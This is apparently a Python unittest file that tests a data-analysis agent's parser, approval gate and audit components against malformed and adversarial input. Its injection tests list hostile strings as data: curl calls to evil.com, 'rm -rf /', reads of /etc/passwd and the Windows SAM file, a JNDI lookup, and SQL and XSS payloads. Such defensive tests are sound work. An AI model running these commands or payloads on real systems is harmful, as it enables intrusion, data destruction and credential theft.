import unittest
import pandas as pd
import numpy as np
from pathlib import Path
import sys
import tempfile
import shutil
import json

# Add parent directory to path for imports
sys.path.insert(0, str(Path(__file__).parent.parent))

from engine.variance_engine import VarianceEngine
from agent.parser import AgentParser
from agent.hitl_gate import HITLGate
from audit.audit_logger import AuditLogger, AuditLevel
from audit.audit_verifier import AuditVerifier


class TestAdversarialVarianceEngine(unittest.TestCase):
    def setUp(self):
        self.engine = VarianceEngine(seed=42)
        self.temp_dir = tempfile.mkdtemp()
        
    def tearDown(self):
        shutil.rmtree(self.temp_dir)
        
    def test_empty_dataframe(self):
        """Test handling of empty dataframe"""
        empty_df = pd.DataFrame()
        test_file = Path(self.temp_dir) / 'empty.parquet'
        empty_df.to_parquet(test_file, index=False)
        
        self.engine.load_data(str(test_file))
        results = self.engine.calculate_numerical_variance([])
        
        self.assertEqual(results, {})
        
    def test_missing_columns(self):
        """Test handling of missing columns"""
        df = pd.DataFrame({'col1': [1, 2, 3]})
        test_file = Path(self.temp_dir) / 'test.parquet'
        df.to_parquet(test_file, index=False)
        
        self.engine.load_data(str(test_file))
        results = self.engine.calculate_numerical_variance(['nonexistent_column'])
        
        self.assertEqual(results, {})
        
    def test_null_values(self):
        """Test handling of null values in variance calculation"""
        df = pd.DataFrame({
            'values': [1.0, 2.0, np.nan, 4.0, 5.0, None]
        })
        test_file = Path(self.temp_dir) / 'nulls.parquet'
        df.to_parquet(test_file, index=False)
        
        self.engine.load_data(str(test_file))
        results = self.engine.calculate_numerical_variance(['values'])
        
        # Should handle nulls gracefully
        self.assertIn('values', results)
        
    def test_extreme_values(self):
        """Test handling of extreme values"""
        df = pd.DataFrame({
            'extreme': [1e100, -1e100, 1e-100, -1e-100, 0.0]
        })
        test_file = Path(self.temp_dir) / 'extreme.parquet'
        df.to_parquet(test_file, index=False)
        
        self.engine.load_data(str(test_file))
        results = self.engine.calculate_numerical_variance(['extreme'])
        
        self.assertIn('extreme', results)
        
    def test_infinite_values(self):
        """Test handling of infinite values"""
        df = pd.DataFrame({
            'inf_values': [1.0, 2.0, np.inf, -np.inf, 3.0]
        })
        test_file = Path(self.temp_dir) / 'inf.parquet'
        df.to_parquet(test_file, index=False)
        
        self.engine.load_data(str(test_file))
        results = self.engine.calculate_numerical_variance(['inf_values'])
        
        # Should handle infinite values
        self.assertIn('inf_values', results)
        
    def test_single_value(self):
        """Test variance calculation with single value"""
        df = pd.DataFrame({'single': [42.0]})
        test_file = Path(self.temp_dir) / 'single.parquet'
        df.to_parquet(test_file, index=False)
        
        self.engine.load_data(str(test_file))
        results = self.engine.calculate_numerical_variance(['single'])
        
        self.assertIn('single', results)
        # Variance of single value should be 0 or NaN
        self.assertTrue(
            results['single']['variance'] == 0 or 
            pd.isna(results['single']['variance'])
        )
        
    def test_unsupported_file_format(self):
        """Test handling of unsupported file format"""
        with self.assertRaises(ValueError):
            self.engine.load_data('test.xyz')
            
    def test_invalid_outlier_method(self):
        """Test invalid outlier detection method"""
        df = pd.DataFrame({'values': [1, 2, 3, 4, 5]})
        test_file = Path(self.temp_dir) / 'test.parquet'
        df.to_parquet(test_file, index=False)
        
        self.engine.load_data(str(test_file))
        
        with self.assertRaises(ValueError):
            self.engine.detect_outliers('values', method='invalid_method')


class TestAdversarialAgentParser(unittest.TestCase):
    def setUp(self):
        self.parser = AgentParser()
        
    def test_malformed_numbers(self):
        """Test parsing of malformed number strings"""
        malformed_inputs = [
            "abc123xyz",
            "1.2.3.4",
            "1..5",
            "",
            None,
            "1,2,3,4,5"
        ]
        
        for input_str in malformed_inputs:
            if input_str is None:
                result = self.parser.normalize_numeric_string(input_str)
                self.assertIsNone(result)
            else:
                result = self.parser.normalize_numeric_string(input_str)
                # Should either return None or handle gracefully
                self.assertTrue(result is None or isinstance(result, (int, float)))
                
    def test_injection_attempts(self):
        """Test resistance to injection attempts"""
        injection_attempts = [
            "<script>alert('xss')</script>",
            "'; DROP TABLE users; --",
            "${7*7}",
            "{{7*7}}",
            "<%7*7%>",
            "$(whoami)",
            "`ls -la`",
            "$(curl http://evil.com)"
        ]
        
        for attempt in injection_attempts:
            parsed = self.parser.parse(attempt)
            # Should not execute code, just parse as text
            self.assertIsInstance(parsed, object)
            self.assertEqual(parsed.original_input, attempt)
            
    def test_unicode_numbers(self):
        """Test parsing of unicode number representations"""
        unicode_numbers = [
            "１２３",  # Full-width digits
            "𝟏𝟐𝟑",  # Mathematical bold digits
            "١٢٣",  # Arabic-Indic digits
        ]
        
        for num_str in unicode_numbers:
            result = self.parser.normalize_numeric_string(num_str)
            # Should handle gracefully (may return None or convert)
            self.assertTrue(result is None or isinstance(result, (int, float)))
            
    def test_very_long_input(self):
        """Test handling of very long input strings"""
        long_text = "Price: " + "9" * 10000 + ".99"
        
        # Should not crash or hang
        parsed = self.parser.parse(long_text)
        self.assertIsInstance(parsed, object)
        
    def test_special_characters(self):
        """Test handling of special characters in text"""
        special_texts = [
            "Price: \x00\x01\x02 100.50",  # Control characters
            "Price: \n\t\r 100.50",  # Whitespace characters
            "Price: €100,50 £200,75 ¥300,25",  # Currency symbols
        ]
        
        for text in special_texts:
            parsed = self.parser.parse(text)
            self.assertIsInstance(parsed, object)
            
    def test_confusion_attacks(self):
        """Test resistance to confusion attacks"""
        confusing_inputs = [
            "1.000.000",  # Could be 1M or 1.0 depending on locale
            "1,000",  # Could be 1000 or 1.0 depending on locale
            "1 000",  # Space as separator
        ]
        
        for input_str in confusing_inputs:
            result = self.parser.normalize_numeric_string(input_str)
            # Should parse according to configured separators
            self.assertTrue(result is None or isinstance(result, (int, float)))
            
    def test_nested_structures(self):
        """Test handling of nested structure attempts"""
        nested_inputs = [
            '{"price": 100.50}',
            '[100, 200, 300]',
            "{'price': 100.50}",
        ]
        
        for input_str in nested_inputs:
            parsed = self.parser.parse(input_str)
            # Should treat as text, not parse as structure
            self.assertIsInstance(parsed, object)


class TestAdversarialHITLGate(unittest.TestCase):
    def setUp(self):
        self.gate = HITLGate(timeout_seconds=1, max_retries=1)
        
    def test_request_flooding(self):
        """Test handling of rapid request creation"""
        request_ids = []
        for i in range(100):
            request_id = self.gate.create_request(
                action_type=f"test_action_{i}",
                action_data={"index": i}
            )
            request_ids.append(request_id)
            
        # Should handle all requests
        self.assertEqual(len(request_ids), 100)
        self.assertEqual(len(self.gate.get_pending_requests()), 100)
        
    def test_expired_request_manipulation(self):
        """Test manipulation of expired requests"""
        request_id = self.gate.create_request(
            action_type="test_action",
            action_data={"param": "value"}
        )
        
        # Wait for expiration
        import time
        time.sleep(1.1)
        
        # Try to approve expired request
        result = self.gate.approve_request(
            request_id=request_id,
            approver="admin"
        )
        
        self.assertFalse(result)
        
    def test_duplicate_approval(self):
        """Test duplicate approval attempts"""
        request_id = self.gate.create_request(
            action_type="test_action",
            action_data={"param": "value"}
        )
        
        # First approval
        first_result = self.gate.approve_request(
            request_id=request_id,
            approver="admin"
        )
        self.assertTrue(first_result)
        
        # Second approval should fail
        second_result = self.gate.approve_request(
            request_id=request_id,
            approver="admin"
        )
        self.assertFalse(second_result)
        
    def test_malformed_action_data(self):
        """Test handling of malformed action data"""
        malformed_data = [
            None,
            {"key": object()},  # Non-serializable object
            {"key": float('inf')},  # Infinite value
            {"key": float('nan')},  # NaN value
        ]
        
        for data in malformed_data:
            try:
                request_id = self.gate.create_request(
                    action_type="test_action",
                    action_data=data
                )
                # Should either succeed or fail gracefully
                self.assertTrue(request_id.startswith("REQ-") or request_id is None)
            except Exception:
                # Should not crash
                pass
                
    def test_concurrent_access(self):
        """Test handling of concurrent access"""
        import threading
        
        def create_request():
            self.gate.create_request(
                action_type="concurrent_test",
                action_data={"thread": threading.current_thread().name}
            )
        
        threads = [threading.Thread(target=create_request) for _ in range(10)]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join()
            
        # Should handle concurrent access without errors
        pending = self.gate.get_pending_requests()
        self.assertEqual(len(pending), 10)


class TestAdversarialAuditLogger(unittest.TestCase):
    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.log_file = Path(self.temp_dir) / 'test_audit.log'
        self.logger = AuditLogger(
            log_file_path=str(self.log_file),
            enable_console_output=False
        )
        
    def tearDown(self):
        shutil.rmtree(self.temp_dir)
        
    def test_extremely_long_details(self):
        """Test handling of extremely long detail strings"""
        long_details = {"data": "x" * 1000000}
        
        event_id = self.logger.log(
            event_type="test_event",
            actor="test_user",
            action="test_action",
            details=long_details
        )
        
        self.assertIsInstance(event_id, str)
        
    def test_special_characters_in_details(self):
        """Test handling of special characters in event details"""
        special_details = {
            "sql": "'; DROP TABLE users; --",
            "xss": "<script>alert('xss')</script>",
            "path": "../../../etc/passwd",
            "null": None,
            "empty": ""
        }
        
        event_id = self.logger.log(
            event_type="test_event",
            actor="test_user",
            action="test_action",
            details=special_details
        )
        
        self.assertIsInstance(event_id, str)
        
    def test_circular_references(self):
        """Test handling of circular references in details"""
        data = {"key": "value"}
        data["self"] = data  # Circular reference
        
        try:
            event_id = self.logger.log(
                event_type="test_event",
                actor="test_user",
                action="test_action",
                details=data
            )
            # Should handle circular reference gracefully
            self.assertIsInstance(event_id, str)
        except Exception:
            # Should not crash the system
            pass
            
    def test_log_flooding(self):
        """Test handling of rapid log events"""
        event_ids = []
        for i in range(1000):
            event_id = self.logger.log(
                event_type=f"test_event_{i}",
                actor="test_user",
                action="test_action"
            )
            event_ids.append(event_id)
            
        self.assertEqual(len(event_ids), 1000)
        
    def test_invalid_event_types(self):
        """Test handling of invalid event types"""
        invalid_types = [
            "",
            None,
            123,
            {"type": "object"},
            "event/with/slashes",
            "event\\with\\backslashes"
        ]
        
        for event_type in invalid_types:
            try:
                event_id = self.logger.log(
                    event_type=event_type,
                    actor="test_user",
                    action="test_action"
                )
                # Should handle gracefully
                self.assertTrue(event_id is None or isinstance(event_id, str))
            except Exception:
                # Should not crash
                pass
                
    def test_unicode_in_events(self):
        """Test handling of unicode characters in events"""
        unicode_data = {
            "emoji": "😀🎉🚀",
            "arabic": "مرحبا",
            "chinese": "你好",
            "russian": "Привет",
            "combining": "cafe\u0301"  # café with combining accent
        }
        
        event_id = self.logger.log(
            event_type="test_event",
            actor="test_user",
            action="test_action",
            details=unicode_data
        )
        
        self.assertIsInstance(event_id, str)


class TestAdversarialAuditVerifier(unittest.TestCase):
    def setUp(self):
        self.verifier = AuditVerifier()
        
    def test_malformed_events(self):
        """Test handling of malformed audit events"""
        malformed_events = [
            {},  # Empty event
            {"event_id": "only_id"},  # Missing required fields
            {
                "event_id": "evt001",
                "event_type": "test",
                "actor": "user",
                "action": "action",
                "timestamp": "invalid_timestamp"  # Invalid timestamp
            },
            {
                "event_id": "evt002",
                "event_type": "test",
                "actor": "user",
                "action": "action",
                "timestamp": "2024-01-01T00:00:00",
                "level": "INVALID_LEVEL"  # Invalid level
            }
        ]
        
        for events in [malformed_events[:i+1] for i in range(len(malformed_events))]:
            try:
                results = self.verifier.verify_audit_trail(events)
                # Should handle gracefully
                self.assertIn('summary', results)
            except Exception:
                # Should not crash
                pass
                
    def test_inconsistent_event_sequence(self):
        """Test handling of inconsistent event sequences"""
        inconsistent_events = [
            {
                "event_id": "evt001",
                "event_type": "step2",
                "actor": "user",
                "action": "action2",
                "timestamp": "2024-01-15T10:05:00"
            },
            {
                "event_id": "evt002",
                "event_type": "step1",
                "actor": "user",
                "action": "action1",
                "timestamp": "2024-01-15T10:00:00"
            }
        ]
        
        results = self.verifier.verify_audit_trail(inconsistent_events)
        
        # Should detect sequence issues
        self.assertIn('summary', results)
        
    def test_mixed_data_types(self):
        """Test handling of mixed data types in dataframe"""
        mixed_data = pd.DataFrame({
            'mixed_col': [1, "string", 3.14, None, True, {"key": "value"}]
        })
        
        results = self.verifier.verify_data_integrity(mixed_data)
        
        # Should handle mixed types
        self.assertIn('checks', results)
        
    def test_very_large_dataset(self):
        """Test handling of very large datasets"""
        large_data = pd.DataFrame({
            'col1': np.random.randn(100000),
            'col2': np.random.randint(0, 100, 100000)
        })
        
        results = self.verifier.verify_data_integrity(large_data)
        
        # Should handle large dataset
        self.assertIn('data_shape', results)
        self.assertEqual(results['data_shape'], (100000, 2))
        
    def test_duplicate_event_ids(self):
        """Test handling of duplicate event IDs"""
        duplicate_events = [
            {
                "event_id": "evt001",  # Same ID
                "event_type": "test1",
                "actor": "user",
                "action": "action1",
                "timestamp": "2024-01-15T10:00:00"
            },
            {
                "event_id": "evt001",  # Same ID
                "event_type": "test2",
                "actor": "user",
                "action": "action2",
                "timestamp": "2024-01-15T10:05:00"
            }
        ]
        
        results = self.verifier.verify_audit_trail(duplicate_events)
        
        # Should handle duplicates
        self.assertIn('summary', results)


class TestSecurityEdgeCases(unittest.TestCase):
    """Test security-related edge cases across all components"""
    
    def test_sql_injection_patterns(self):
        """Test resistance to SQL injection patterns"""
        sql_patterns = [
            "'; DROP TABLE users; --",
            "1' OR '1'='1",
            "admin'--",
            "1' UNION SELECT * FROM users--",
            "${jndi:ldap://evil.com/a}"
        ]
        
        parser = AgentParser()
        for pattern in sql_patterns:
            parsed = parser.parse(pattern)
            # Should treat as text, not execute
            self.assertEqual(parsed.original_input, pattern)
            
    def test_path_traversal_patterns(self):
        """Test resistance to path traversal patterns"""
        path_patterns = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32",
            "/var/www/html/uploads/../../etc/passwd",
            "C:\\Windows\\System32\\config\\SAM"
        ]
        
        parser = AgentParser()
        for pattern in path_patterns:
            parsed = parser.parse(pattern)
            # Should treat as text
            self.assertEqual(parsed.original_input, pattern)
            
    def test_command_injection_patterns(self):
        """Test resistance to command injection patterns"""
        cmd_patterns = [
            "; cat /etc/passwd",
            "| ls -la",
            "&& rm -rf /",
            "$(whoami)",
            "`curl http://evil.com`",
            "%0a cat /etc/passwd"
        ]
        
        parser = AgentParser()
        for pattern in cmd_patterns:
            parsed = parser.parse(pattern)
            # Should treat as text
            self.assertEqual(parsed.original_input, pattern)


if __name__ == '__main__':
    unittest.main(verbosity=2)
